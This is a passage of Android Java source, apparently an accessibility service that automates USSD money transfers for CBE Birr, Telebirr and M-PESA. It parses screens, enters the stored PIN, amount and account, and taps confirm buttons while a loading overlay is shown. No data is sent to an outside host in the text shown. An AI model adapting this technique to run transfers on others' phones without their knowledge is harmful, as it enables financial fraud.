                                freshInput.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
                                Bundle retryArgs = new Bundle();
                                retryArgs.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, retryArgs);
                            }
                        }
                        boolean clicked = clickButtonByLabels(
                            freshRoot,
                            new String[]{"Send", "SEND", "Reply", "REPLY", "OK", "Submit", "Confirm", "ላክ", "እሺ"}
                        );
                        long doneMs = System.currentTimeMillis();
                        walletMpesaReplyPending = false;
                        if (clicked) {
                            lastWalletMpesaAutoStage = stage;
                            lastWalletMpesaReplyAtMs = doneMs;
                            lastWalletMpesaPageSig = pageSig != null ? pageSig : "";
                            if (isNextPage99) {
                                lastWalletMpesaSent99Count++;
                            }
                            lastCapturedTime = doneMs;
                            mainHandler.removeCallbacks(walletMpesaRecheckRunnable);
                            mainHandler.postDelayed(walletMpesaRecheckRunnable, 1100L);
                        } else {
                            lastCapturedTime = 0L;
                            mainHandler.removeCallbacks(walletMpesaRecheckRunnable);
                            mainHandler.postDelayed(walletMpesaRecheckRunnable, 450L);
                        }
                    } catch (Throwable ignored) {
                        walletMpesaReplyPending = false;
                    }
                }
            }, 170L);
        } catch (Throwable ignored) {
            walletMpesaReplyPending = false;
        }
    }

    public boolean cancelActiveUssdDialog() {
        isRemoteOwnerUssdActive = false;
        sawRemoteDialog = false;
        waitingPostCloseNotifications = false;
        remotePostCloseWindowUntilMs = 0L;
        MainActivity.isExpectingUssdResponse = false;
        mainHandler.removeCallbacks(remoteWatchdogRunnable);
        mainHandler.removeCallbacks(delayedFinishRemoteUssdRunnable);
        hideLoadingOverlay();
        CallBridgeHelper.releaseUssdWakeLock();
        boolean dismissed = false;
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                dismissed = clickButtonByLabels(
                    root,
                    new String[]{"Cancel", "CANCEL", "Dismiss", "Close", "End", "Stop", "OK", "ይቅር", "ዝጋ"}
                );
            }
            if (!dismissed) {
                performGlobalAction(GLOBAL_ACTION_BACK);
            }
            if (MainActivity.currentInstance != null) {
                Intent mainIntent = new Intent(this, MainActivity.class);
                mainIntent.addFlags(0x30020000);
                startActivity(mainIntent);
            }
        } catch (Throwable ignored) {
        }
        return true;
    }

    private static String extractCleanRealCbeError(String rawText) {
        if (rawText == null) return "Real CBE transfer failed.";
        String[] lines = rawText.split("\\r?\\n");
        StringBuilder sb = new StringBuilder();
        for (String raw : lines) {
            String line = raw != null ? raw.trim() : "";
            if (line.isEmpty()) continue;
            String lower = line.toLowerCase(Locale.US);
            if ("phone".equals(lower)
                || "ussd".equals(lower)
                || "ok".equals(lower)
                || "cancel".equals(lower)
                || "send".equals(lower)
                || "reply".equals(lower)
                || "dismiss".equals(lower)
                || "close".equals(lower)
                || "እሺ".equals(line)
                || "ይቅር".equals(line)
                || "ላክ".equals(line)) {
                continue;
            }
            if (sb.length() > 0) sb.append(" ");
            sb.append(line);
            if (sb.length() >= 180) break;
        }
        String res = sb.toString().replaceAll("\\s+", " ").trim();
        return res.isEmpty() ? "Real CBE transfer failed." : res;
    }

    private static String parseDepositConfirmName(String fullText) {
        if (fullText == null) return "";
        String[] lines = fullText.split("\\r?\\n");
        boolean sawDeposit = false;
        for (String raw : lines) {
            String line = raw != null ? raw.trim() : "";
            if (line.isEmpty()) continue;
            String lower = line.toLowerCase(Locale.US);
            if (!sawDeposit) {
                if (lower.contains("deposit amount") || lower.contains("transfer amount")) {
                    sawDeposit = true;
                }
                continue;
            }
            if (lower.matches("^(?:0|1|2)\\s*[.):\\-]?\\s*(?:ok|yes|confirm|continue|cancel|abort|no|ቀጥል|አዎ|እሺ|አቋርጥ|ሰርዝ|አይ)$")
                || lower.equals("phone")
                || lower.equals("ussd")
                || lower.equals("ok")
                || lower.equals("cancel")
                || lower.equals("send")
                || lower.equals("reply")
                || lower.equals("ላክ")
                || lower.equals("ይቅር")
                || line.matches("^[\\d.,\\s]+$")) {
                continue;
            }
            String candidate = sanitizeAccountNamePrefix(line);
            if (candidate.length() >= 2 && !isInvalidUssdReceiverName(candidate)) {
                return candidate;
            }
        }
        return "";
    }

    private void sendRealCbeStepReplyAsync(
        final int stage,
        final String replyText,
        final String pageSig,
        final boolean isPinStep,
        final boolean isNextBankListPage
    ) {
        if (replyText == null || replyText.trim().isEmpty()) return;
        final long startMs = System.currentTimeMillis();
        if (realCbeReplyPending && (startMs - realCbeReplyPendingAtMs) < 1100L) {
            return;
        }
        if (isPinStep && realCbePinSent) {
            return;
        }
        final String cleanReply = replyText.trim();
        try {
            AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
            if (root == null) return;
            AccessibilityNodeInfo input = findFirstEditableNode(root);
            if (input == null) return;

            input.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
            if (input.isClickable()) {
                input.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            }
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
            boolean setOk = input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
            if (!setOk) {
                mainHandler.removeCallbacks(realCbeRecheckRunnable);
                mainHandler.postDelayed(realCbeRecheckRunnable, 350L);
                return;
            }

            realCbeReplyPending = true;
            realCbeReplyPendingAtMs = startMs;
            lastCapturedTime = startMs;

            mainHandler.postDelayed(new Runnable() {
                @Override
                public void run() {
                    try {
                        if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive || !pendingRealCbeTransferActive) {
                            realCbeReplyPending = false;
                            return;
                        }
                        AccessibilityNodeInfo freshRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
                        if (freshRoot == null) {
                            realCbeReplyPending = false;
                            mainHandler.removeCallbacks(realCbeRecheckRunnable);
                            mainHandler.postDelayed(realCbeRecheckRunnable, 450L);
                            return;
                        }
                        AccessibilityNodeInfo freshInput = findFirstEditableNode(freshRoot);
                        if (freshInput != null) {
                            CharSequence curTxt = freshInput.getText();
                            if (curTxt == null || !cleanReply.equals(curTxt.toString().trim())) {
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
                                Bundle retryArgs = new Bundle();
                                retryArgs.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, retryArgs);
                            }
                        }
                        boolean clicked = clickButtonByLabels(
                            freshRoot,
                            new String[]{"Send", "SEND", "Reply", "REPLY", "OK", "Ok", "Submit", "Confirm", "Next", "NEXT", "ላክ", "እሺ"}
                        );
                        long doneMs = System.currentTimeMillis();
                        realCbeReplyPending = false;
                        if (clicked) {
                            if (isPinStep) {
                                realCbePinSent = true;
                            }
                            if (isNextBankListPage) {
                                realOtherBankNextCount++;
                            }
                            lastRealCbeStage = stage;
                            lastRealCbeReplyAtMs = doneMs;
                            lastRealCbePageSig = pageSig != null ? pageSig : "";
                            lastCapturedTime = doneMs;
                            mainHandler.removeCallbacks(realCbeRecheckRunnable);
                            mainHandler.postDelayed(realCbeRecheckRunnable, 1000L);
                        } else {
                            lastCapturedTime = 0L;
                            mainHandler.removeCallbacks(realCbeRecheckRunnable);
                            mainHandler.postDelayed(realCbeRecheckRunnable, 450L);
                        }
                    } catch (Throwable ignored) {
                        realCbeReplyPending = false;
                    }
                }
            }, 170L);
        } catch (Throwable ignored) {
            realCbeReplyPending = false;
        }
    }

    private void finishRealCbeTransfer(
        AccessibilityNodeInfo rootNode,
        final boolean ok,
        final String receiverName,
        final String error
    ) {
        final boolean wasOtherBankTransfer = "otherbank".equals(pendingRealCbeMode);
        final String cleanName = receiverName != null ? receiverName.trim().replaceAll("\\s+", " ") : "";
        final String cleanError = error != null ? error.trim() : "";
        MainActivity.isExpectingUssdResponse = false;
        mainHandler.removeCallbacks(localUssdTimeoutRunnable);
        resetLocalUssdPaginationState();
        clearPendingLocalUssdMeta();
        lastCapturedTime = System.currentTimeMillis();

        AccessibilityNodeInfo dismissRoot = resolveTelecomRoot(rootNode, null);
        if (dismissRoot == null) {
            try {
                dismissRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
            } catch (Throwable ignored) {
            }
        }
        if (dismissRoot != null) {
            boolean dismissed = clickButtonByLabels(
                dismissRoot,
                new String[]{"OK", "Ok", "ok", "Cancel", "CANCEL", "Dismiss", "Close", "End", "Stop", "እሺ", "ይቅር", "ዝጋ"}
            );
            if (!dismissed) {
                performGlobalAction(GLOBAL_ACTION_BACK);
            }
        }
        try {
            Intent mainIntent = new Intent(this, MainActivity.class);
            mainIntent.addFlags(0x30020000);
            startActivity(mainIntent);
        } catch (Throwable ignored) {
        }

        mainHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (MainActivity.currentInstance != null) {
                    if (wasOtherBankTransfer) {
                        MainActivity.currentInstance.onRealOtherBankTransferResult(ok, cleanName, cleanError);
                    } else {
                        MainActivity.currentInstance.onRealCbeTransferResult(ok, cleanName, cleanError);
                    }
                }
                mainHandler.postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        hideLoadingOverlay();
                        clearTransferSnapshot();
                        if (MainActivity.currentInstance != null) {
                            MainActivity.currentInstance.onTransferOverlayHidden();
                        }
                    }
                }, 420L);
            }
        }, 380L);
    }

    private void handleRealCbeTransferEvent(AccessibilityNodeInfo rootNode, String fullText) {
        if (!MainActivity.isExpectingUssdResponse || !pendingRealCbeTransferActive || rootNode == null) {
            return;
        }
        AccessibilityNodeInfo telecomRoot = resolveTelecomRoot(rootNode, null);
        if (telecomRoot == null) {
            return;
        }
        rootNode = telecomRoot;
        String liveRootText = getAllText(rootNode).trim();
        if (!liveRootText.isEmpty()) {
            fullText = liveRootText;
        }
        long now = System.currentTimeMillis();
        if (realCbeReplyPending && (now - realCbeReplyPendingAtMs) < 1100L) {
            return;
        }
        String lowerText = fullText != null ? fullText.toLowerCase(Locale.US) : "";
        boolean hasInput = hasEditableNode(rootNode);

        if (!hasInput) {
            boolean isSuccessBanner =
                fullText.contains("እየተስተናገደ")
                || fullText.contains("ማረጋገጫ መልዕክት")
                || fullText.contains("በሂደት ላይ")
                || fullText.contains("ተሳክቷል")
                || fullText.contains("ተላልፏል")
                || lowerText.contains("being processed")
                || lowerText.contains("request is being processed")
                || lowerText.contains("confirmation message")
                || lowerText.contains("wait for cbe birr")
                || (realCbePinSent && (lowerText.contains("thank you")
                    || lowerText.contains("success")
                    || lowerText.contains("completed")
                    || lowerText.contains("receive sms")
                    || lowerText.contains("receive an sms")
                    || lowerText.contains("been submitted")
                    || lowerText.contains("will notify")
                    || fullText.contains("ይደርስዎታል")
                    || fullText.contains("እናመሰግናለን")));
            if (isSuccessBanner) {
                finishRealCbeTransfer(rootNode, true, realCbeResolvedName, "");
                return;
            }

            String cleanedCheck = extractCleanRealCbeError(fullText);
            boolean isRunningBanner = lowerText.contains("ussd code running")
                || lowerText.contains("running ussd")
                || lowerText.contains("ussd running")
                || lowerText.contains("running code")
                || lowerText.contains("please wait")
                || lowerText.contains("connecting")
                || lowerText.contains("sending")
                || (!realCbePinSent && lowerText.contains("processing"))
                || fullText.contains("በማሄድ ላይ")
                || fullText.contains("በማስኬድ ላይ")
                || fullText.contains("በመጫን ላይ")
                || fullText.contains("ይጠብቁ")
                || "Real CBE transfer failed.".equals(cleanedCheck);
            if (isRunningBanner) {
                mainHandler.removeCallbacks(realCbeRecheckRunnable);
                mainHandler.postDelayed(realCbeRecheckRunnable, 800L);
                return;
            }

            boolean isErrorKeyword =
                lowerText.contains("invalid")
                || lowerText.contains("incorrect")
                || lowerText.contains("wrong")
                || lowerText.contains("insufficient")
                || lowerText.contains("not enough")
                || lowerText.contains("low balance")
                || lowerText.contains("balance is not")
                || lowerText.contains("exceed")
                || lowerText.contains("limit")
                || lowerText.contains("failed")
                || lowerText.contains("unable")
                || lowerText.contains("connection problem")
                || lowerText.contains("unknown application")
                || lowerText.contains("mmi")
                || lowerText.contains("system busy")
                || lowerText.contains("blocked")
                || lowerText.contains("locked")
                || lowerText.contains("try again")
                || fullText.contains("ይቅርታ")
                || fullText.contains("ስህተት")
                || fullText.contains("በቂ")
                || fullText.contains("የተሳሳተ")
                || fullText.contains("ትክክል አይደለም")
                || fullText.contains("ያልተሳካ")
                || fullText.contains("አልተሳካም")
                || fullText.contains("አልተቻለም")
                || fullText.contains("ደግመው ይሞክሩ")
                || fullText.contains("ተቆልፏል");
            boolean hasOkDismissBtn = findButtonByLabelsRecursive(
                rootNode,
                new String[]{"OK", "Ok", "ok", "Dismiss", "Close", "እሺ", "ዝጋ"}
            ) != null;
            if (isErrorKeyword || (hasOkDismissBtn && (now - lastRealCbeReplyAtMs) >= 400L && cleanedCheck.length() > 3)) {
                finishRealCbeTransfer(rootNode, false, realCbeResolvedName, cleanedCheck);
            } else {
                mainHandler.removeCallbacks(realCbeRecheckRunnable);
                mainHandler.postDelayed(realCbeRecheckRunnable, 800L);
            }
            return;
        }

        int stage = 0;
        String reply = "";
        boolean isPinStep = false;
        boolean isNextBankListPage = false;
        boolean isPhoneMode = "phone".equals(pendingRealCbeMode);
        boolean isOtherBankMode = "otherbank".equals(pendingRealCbeMode);
        String normalizedPageSig = fullText != null ? fullText.replaceAll("\\s+", " ").trim() : "";
        String pageSig = isOtherBankMode
            ? buildBankPageSignature(fullText)
            : (normalizedPageSig.length() > 240 ? normalizedPageSig.substring(0, 240) : normalizedPageSig);
        boolean hasConfirmMenu = Pattern.compile(
            "(?is)(?:^|\\r?\\n|\\s)(?:1\\s*[.):\\-]?\\s*(?:ok|yes|confirm|continue|ቀጥል|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:cancel|abort|አቋርጥ|ሰርዝ)|2\\s*[.):\\-]?\\s*(?:cancel|no|ሰርዝ|አይ))"
        ).matcher(fullText).find();
        boolean hasMultiOptionMenu = Pattern.compile("(?m)^\\s*1(?:\\s*[.):\\-]\\s*|\\s+)[A-Za-z\\u1200-\\u137F]").matcher(fullText).find()
            && Pattern.compile("(?m)^\\s*2(?:\\s*[.):\\-]\\s*|\\s+)(?!cancel\\b|no\\b|ሰርዝ|አይ)[A-Za-z\\u1200-\\u137F]", Pattern.CASE_INSENSITIVE).matcher(fullText).find();
        boolean hasAmountCue = lowerText.contains("deposit amount")
            || lowerText.contains("transfer amount")
            || lowerText.contains("amount to be transfer")
            || Pattern.compile("(?i)\\bamount\\b").matcher(lowerText).find()
            || Pattern.compile("(?i)\\b(?:birr|etb)\\b").matcher(lowerText).find()
            || fullText.contains("የሚላከው መጠን")
            || fullText.contains("የብር መጠን")
            || fullText.contains("የገንዘብ መጠን")
            || fullText.contains("መጠን");

        if ((lowerText.contains("enter pin")
                || lowerText.contains("enter your pin")
                || lowerText.contains("cbebirr pin")
                || (Pattern.compile("(?i)\\bpin\\b").matcher(lowerText).find()
                    && !lowerText.contains("deposit")
                    && !lowerText.contains("accountname")
                    && !lowerText.contains("account name"))
                || fullText.contains("የሚስጥር ቁጥር")
                || fullText.contains("ሚስጥር ቁጥር")
                || fullText.contains("ፒን"))
            && !hasMultiOptionMenu
            && !hasConfirmMenu) {
            if (realCbePinSent) {
                finishRealCbeTransfer(rootNode, false, realCbeResolvedName, "CBEBirr USSD requested PIN again (possible incorrect PIN).");
                return;
            }
            stage = 7;
            reply = pendingRealCbePin;
            isPinStep = true;
        } else if (hasConfirmMenu
            && (hasAmountCue
                || (isPhoneMode && (fullText.contains("ገንዘብ ለመላክ ያረጋግጡ") || fullText.contains("ያረጋግጡ") || lowerText.contains("confirm"))))) {
            String parsedName = parseAccountName(fullText);
            if ((parsedName == null || parsedName.trim().isEmpty()) && !isPhoneMode && !isOtherBankMode) {
                parsedName = parseDepositConfirmName(fullText);
            }
            if (parsedName != null && !parsedName.trim().isEmpty()) {
                realCbeResolvedName = parsedName.trim().replaceAll("\\s+", " ");
            }
            stage = 6;
            reply = extractMenuOptionNumber(fullText, "(?:ቀጥል|OK|Yes|Continue|Confirm|አዎ|እሺ)", "1");
        } else if (isOtherBankMode
            && (hasAmountCue
                || lowerText.contains("enter amount")
                || lowerText.contains("enter the amount")
                || fullText.contains("መጠን ያስገቡ")
                || fullText.contains("ብር ያስገቡ"))
            && !hasMultiOptionMenu
            && !hasConfirmMenu) {
            String parsedName = parseAccountName(fullText);
            if (parsedName != null && !parsedName.trim().isEmpty()) {
                realCbeResolvedName = parsedName.trim().replaceAll("\\s+", " ");
            }
            stage = 5;
            reply = pendingRealCbeAmount;
        } else if (!isOtherBankMode
            && (lowerText.contains("enter amount")
                || lowerText.contains("enter the amount")
                || hasAmountCue
                || fullText.contains("መጠን ያስገቡ")
                || fullText.contains("ብር ያስገቡ"))
            && !hasMultiOptionMenu
            && !hasConfirmMenu
            && !lowerText.contains("accountname")
            && !lowerText.contains("account name")
            && !fullText.contains("የሂሳብ ባለቤት")
            && !fullText.contains("የሒሳብ ባለቤት")) {
            stage = 5;
            reply = pendingRealCbeAmount;
        } else if (isOtherBankMode
            && !hasMultiOptionMenu
            && !hasConfirmMenu
            && !lowerText.contains("transfering to")
            && !lowerText.contains("transferring to")
            && !is847BankListScreen(fullText, lowerText, pendingRealBankHints)
            && (lowerText.contains("receiver's account")
                || lowerText.contains("receivers account")
                || lowerText.contains("account number")
                || Pattern.compile("(?i)\\baccount\\b").matcher(lowerText).find()
                || fullText.contains("ሒሳብ ቁጥር")
                || fullText.contains("ሂሳብ ቁጥር")
                || fullText.contains("የአካውንት ቁጥር")
                || fullText.contains("አካውንት ቁጥር")
                || fullText.contains("አካውንት")
                || fullText.contains("ሒሳብ")
                || fullText.contains("ሂሳብ"))) {
            stage = 4;
            reply = pendingRealCbeAccount;
        } else if (isOtherBankMode && is847BankListScreen(fullText, lowerText, pendingRealBankHints)) {
            stage = 3;
            String foundBankOpt = find847BankOptionOnScreen(
                fullText,
                pendingRealBankHints,
                pendingRealBankMenuNum
            );
            if (!foundBankOpt.isEmpty()) {
                reply = foundBankOpt;
            } else {
                String nextOpt = find847NextOptionNumber(fullText);
                if (!nextOpt.isEmpty() && realOtherBankNextCount < 8) {
                    reply = nextOpt;
                    isNextBankListPage = true;
                } else {
                    finishRealCbeTransfer(rootNode, false, "", "Target bank not found in *847# list.");
                    return;
                }
            }
        } else if (!isPhoneMode
            && !isOtherBankMode
            && (lowerText.contains("accountname")
                || lowerText.contains("account name")
                || fullText.contains("የሂሳብ ባለቤት")
                || fullText.contains("የሒሳብ ባለቤት")
                || ((lowerText.contains("bank account") || lowerText.contains("name") || fullText.contains("ስም")) && hasConfirmMenu))) {
            String parsedName = parseAccountName(fullText);
            if (parsedName != null && !parsedName.trim().isEmpty()) {
                realCbeResolvedName = parsedName.trim().replaceAll("\\s+", " ");
            }
            stage = 4;
            reply = extractMenuOptionNumber(fullText, "(?:ቀጥል|OK|Yes|Continue|Confirm|አዎ|እሺ)", "1");
        } else if (isPhoneMode
            && (fullText.contains("የተቀባዩን ስልክ ቁጥር")
                || fullText.contains("የተቀባይ ስልክ")
                || fullText.contains("ስልክ ቁጥር")
                || fullText.contains("ሞባይል ቁጥር")
                || lowerText.contains("phone number")
                || lowerText.contains("mobile number")
                || lowerText.contains("receiver"))
            && !hasMultiOptionMenu
            && !hasConfirmMenu) {
            stage = 3;
            reply = pendingRealCbeAccount;
        } else if (!isPhoneMode
            && !isOtherBankMode
            && (lowerText.contains("enter cbe bank account")
                || lowerText.contains("cbe bank account")
                || lowerText.contains("receiver's account")
                || lowerText.contains("receivers account")
                || lowerText.contains("account number")
                || Pattern.compile("(?i)\\baccount\\b").matcher(lowerText).find()
                || fullText.contains("ሒሳብ ቁጥር")
                || fullText.contains("ሂሳብ ቁጥር")
                || fullText.contains("የአካውንት ቁጥር")
                || fullText.contains("አካውንት ቁጥር")
                || fullText.contains("አካውንት")
                || fullText.contains("ሒሳብ")
                || fullText.contains("ሂሳብ"))
            && !lowerText.contains("accountname")
            && !lowerText.contains("account name")
            && !fullText.contains("የሂሳብ ባለቤት")
            && !fullText.contains("የሒሳብ ባለቤት")
            && !hasMultiOptionMenu
            && !hasConfirmMenu) {
            stage = 3;
            reply = pendingRealCbeAccount;
        } else if (hasMultiOptionMenu
            && (lowerText.contains("transfer to cbe account")
                || lowerText.contains("transfer to cbe")
                || lowerText.contains("send to cbe")
                || lowerText.contains("condominium loan")
                || lowerText.contains("transfer to other bank")
                || lowerText.contains("other bank")
                || fullText.contains("ወደ ሲቢኢ")
                || lowerText.contains("ወደ cbe")
                || fullText.contains("ወደ ኢትዮጵያ ንግድ ባንክ")
                || fullText.contains("ንግድ ባንክ")
                || fullText.contains("ወደ ሌላ ባንክ")
                || fullText.contains("ሌላ ባንክ")
                || fullText.contains("ለተመዘገበ"))) {
            stage = 2;
            if (isOtherBankMode) {
                reply = extractMenuOptionNumber(
                    fullText,
                    "(?:Transfer\\s*to\\s*Other\\s*Banks?|Other\\s*Banks?|ወደ\\s*ሌላ\\s*ባንክ|ወደ\\s*ሌሎች\\s*ባንኮች|ሌላ\\s*ባንክ|Tran(?!sfer\\s*to\\s*CBE))",
                    "4"
                );
            } else {
                reply = isPhoneMode
                    ? extractMenuOptionNumber(
                        fullText,
                        "(?:ብር\\s*ለመላክ|ወደ\\s*(?:ሲቢኢ\\s*ብር|ሲቢኢብር|ሞባይል|ስልክ)|ለተመዘገበ|Send\\s*(?:to\\s*)?(?:Wallet|Mobile|Phone|Money|Registered|CBEBirr)|Wallet)",
                        "1"
                    )
                    : extractMenuOptionNumber(
                        fullText,
                        "(?:Transfer\\s*to\\s*CBE\\s*(?:Bank\\s*)?Account|Send\\s*to\\s*CBE\\s*(?:Bank\\s*)?Account|To\\s*CBE\\s*(?:Bank\\s*)?Account|CBE\\s*(?:Bank\\s*)?Account|Transfer\\s*to\\s*CBE(?!\\s*Birr|Birr|\\s*ብር|ብር)|Send\\s*to\\s*CBE(?!\\s*Birr|Birr|\\s*ብር|ብር)|ወደ\\s*ሲቢኢ\\s*(?:ባንክ|ሂሳብ|ሒሳብ|አካውንት)|ወደ\\s*CBE\\s*(?:Bank|Account)|ወደ\\s*(?:የ?ኢትዮጵያ\\s*)?ንግድ\\s*ባንክ|ንግድ\\s*ባንክ|ወደ\\s*ሲቢኢ(?!\\s*ብር|ብር)|ወደ\\s*CBE(?!\\s*Birr|Birr|ብር))",
                        "2"
                    );
            }
        } else if (hasMultiOptionMenu
            && (fullText.contains("ብር ለመላክ")
                || fullText.contains("ብር ለማውጣት")
                || fullText.contains("የአየር ሰዓት")
                || lowerText.contains("cbe birr")
                || lowerText.contains("cbebirr")
                || (lowerText.contains("send money") && (lowerText.contains("withdraw") || lowerText.contains("cash out") || lowerText.contains("airtime") || lowerText.contains("buy") || lowerText.contains("pay"))))) {
            stage = 1;
            reply = extractMenuOptionNumber(
                fullText,
                "(?:ብር\\s*ለመላክ|Send\\s*Money)",
                "1"
            );
        }

        if (stage > 0 && !reply.isEmpty()) {
            long elapsed = now - lastRealCbeReplyAtMs;
            boolean sameScreenRecent = pageSig.equals(lastRealCbePageSig) && elapsed < 2600L;
            boolean sameStageRecent = !(isOtherBankMode && stage == 3) && (stage == lastRealCbeStage) && elapsed < 2600L;
            if (!sameScreenRecent && !sameStageRecent) {
                sendRealCbeStepReplyAsync(stage, reply, pageSig, isPinStep, isNextBankListPage);
            } else {
                long waitMs = Math.max(300L, Math.min(1800L, 2650L - elapsed));
                mainHandler.removeCallbacks(realCbeRecheckRunnable);
                mainHandler.postDelayed(realCbeRecheckRunnable, waitMs);
            }
        }
    }

    private void extractAndForward(AccessibilityNodeInfo rootNode, String eventText) {
        if (!MainActivity.isExpectingUssdResponse || rootNode == null) {
            return;
        }
        AccessibilityNodeInfo verifiedRoot = resolveTelecomRoot(rootNode, null);
        if (verifiedRoot == null) {
            return;
        }
        rootNode = verifiedRoot;
        String rootText = getAllText(rootNode);
        String fullText = (rootText + "\n" + eventText).trim();
        if (pendingRealCbeTransferActive) {
            handleRealCbeTransferEvent(rootNode, rootText.trim().isEmpty() ? fullText : rootText);
            return;
        }
        if (rootNode != null) {
            String activePkg = rootNode.getPackageName() != null
                ? rootNode.getPackageName().toString().toLowerCase(Locale.US)
                : "";
            String lowerDualCheck = fullText.toLowerCase(Locale.US);
            boolean isSystemTelecomPkg = activePkg.contains("telecom")
                || activePkg.contains("phone")
                || activePkg.contains("telephonyui")
                || "android".equals(activePkg);
            boolean isSimChooserPrompt = isSystemTelecomPkg
                && !hasEditableNode(rootNode)
                && (lowerDualCheck.contains("select sim")
                    || lowerDualCheck.contains("choose sim")
                    || lowerDualCheck.contains("choose a sim")
                    || lowerDualCheck.contains("select a sim")
                    || (lowerDualCheck.contains("sim 1") && lowerDualCheck.contains("sim 2")));
            if (isSimChooserPrompt) {
                cancelLocalUssdSession("Dual-SIM prompt appeared. Set a default Call SIM in Phone Settings.");
                return;
            }
        }

        // Handle Page 2 of Safaricom M-PESA (*733#) after auto-sending "99"
        if (hasSentMpesaNextPage && !pendingMpesaPartialName.isEmpty()) {
            if (!hasMpesaNextPage(fullText) && isMpesaFinalConfirmScreen(fullText)) {
                String cont = parseMpesaPage2Continuation(rootText.trim().isEmpty() ? fullText : rootText);
                String combined = pendingMpesaPartialName;
                if (!cont.isEmpty()) {
                    String upperBase = combined.toUpperCase(Locale.US);
                    String upperCont = cont.toUpperCase(Locale.US);
                    if (!upperBase.endsWith(upperCont) && !upperBase.contains(upperCont)) {
                        combined = (combined + " " + cont).replaceAll("\\s+", " ").trim();
                    }
                }
                resetLocalUssdPaginationState();
                finishLocalReceiverExtraction(rootNode, combined);
                return;
            }
            // Wait for Page 2 while avoiding re-sending "99"
            if (System.currentTimeMillis() - mpesaNextSentAtMs < 3000L) {
                return;
            }
        }

        final String accountName = parseAccountName(fullText);
        if (accountName == null || accountName.isEmpty()) {
            // Handle interactive Telebirr (*127#) step-by-step menus or fallback safely
            if (pendingLocalDialCode.startsWith("*127") && !pendingLocalTargetPhone.isEmpty()) {
                long now = System.currentTimeMillis();
                if (telebirrReplyPending && (now - telebirrReplyPendingAtMs) < 1200L) {
                    return;
                }
                String lowerText = fullText.toLowerCase(Locale.US);
                boolean isConfirmScreen = fullText.contains("ያረጋግጡ")
                    || fullText.contains("1.አዎ")
                    || fullText.contains("1. አዎ")
                    || lowerText.contains("please confirm")
                    || lowerText.contains("1. yes")
                    || lowerText.contains("1.yes");
                if (!isConfirmScreen && hasEditableNode(rootNode)) {
                    int stage = 0;
                    String reply = "";
                    if (((fullText.contains("ስልክ ቁጥር") || fullText.contains("ስልክ"))
                            && (fullText.contains("ያስገቡ") || fullText.contains("የተቀባዩ") || fullText.contains("የተቀባይ")))
                        || ((lowerText.contains("phone number") || lowerText.contains("mobile number") || lowerText.contains("recipient number"))
                            && (lowerText.contains("enter") || lowerText.contains("please"))
                            && !fullText.contains("1.")
                            && !fullText.contains("2."))) {
                        stage = 4;
                        reply = pendingLocalTargetPhone;
                    } else if (fullText.contains("የተቀባዩ ቁጥር")
                        || fullText.contains("የተቀባይ ቁጥር")
                        || fullText.contains("በመዝገቡት ቁጥር")
                        || (lowerText.contains("recipient") && (lowerText.contains("favorite") || lowerText.contains("saved") || lowerText.contains("1.")))) {
                        stage = 3;
                        reply = extractMenuOptionNumber(fullText, "(?:የተቀባዩ?\\s*ቁጥር|Recipient\\s*Number|Enter\\s*Number)", "1");
                    } else if ((fullText.contains("ወደ ቴሌብር") || lowerText.contains("to telebirr"))
                        && (fullText.contains("ወደ ባንክ")
                            || fullText.contains("ወደ ዋሌት")
                            || fullText.contains("ገንዘብ ለመላክ")
                            || lowerText.contains("to bank")
                            || lowerText.contains("to wallet")
                            || lowerText.contains("send money"))) {
                        stage = 2;
                        reply = extractMenuOptionNumber(fullText, "(?:ወደ\\s*ቴሌብር|To\\s*telebirr)", "1");
                    } else if ((fullText.contains("ገንዘብ መላክ") || lowerText.contains("send money"))
                        && (fullText.contains("ሚስጥር ቁጥር")
                            || fullText.contains("ፋይናንሺያል")
                            || fullText.contains("አየርሰዓት")
                            || fullText.contains("ቴሌብር")
                            || lowerText.contains("telebirr")
                            || lowerText.contains("financial")
                            || lowerText.contains("airtime"))
                        && !fullText.contains("ወደ ቴሌብር")
                        && !lowerText.contains("to telebirr")) {
                        stage = 1;
                        reply = extractMenuOptionNumber(fullText, "(?:ገንዘብ\\s*መላክ|Send\\s*Money)", "2");
                    }
                    if (stage > 0 && !reply.isEmpty() && (stage != lastTelebirrAutoStage || (now - lastTelebirrReplyAtMs) >= 2600L)) {
                        sendTelebirrStepReplyAsync(stage, reply);
                        return;
                    }
                } else if (!isConfirmScreen) {
                    boolean isRunningBanner = lowerText.contains("ussd code running");
                    boolean isErrorDialog = !isRunningBanner && (
                        lowerText.contains("invalid")
                            || lowerText.contains("connection problem")
                            || lowerText.contains("unknown application")
                            || lowerText.contains("unable to process")
                            || lowerText.contains("not registered")
                            || lowerText.contains("unregistered")
                            || lowerText.contains("failed")
                            || lowerText.contains("wrong")
                            || lowerText.contains("mmi")
                            || lowerText.contains("try again")
                            || fullText.contains("ይቅርታ")
                            || fullText.contains("ስህተት")
                            || fullText.contains("ያልተሳካ")
                            || fullText.contains("አልተሳካም")
                            || fullText.contains("አልተመዘገበም")
                            || fullText.contains("አልተቻለም")
                            || fullText.contains("ትክክል አይደለም")
                            || fullText.contains("ደግመው ይሞክሩ")
                    );
                    if (isErrorDialog) {
                        if (pendingLocalDialCode.startsWith("*127*") && !hasTriedTelebirrMenuFallback) {
                            hasTriedTelebirrMenuFallback = true;
                            pendingLocalDialCode = "*127#";
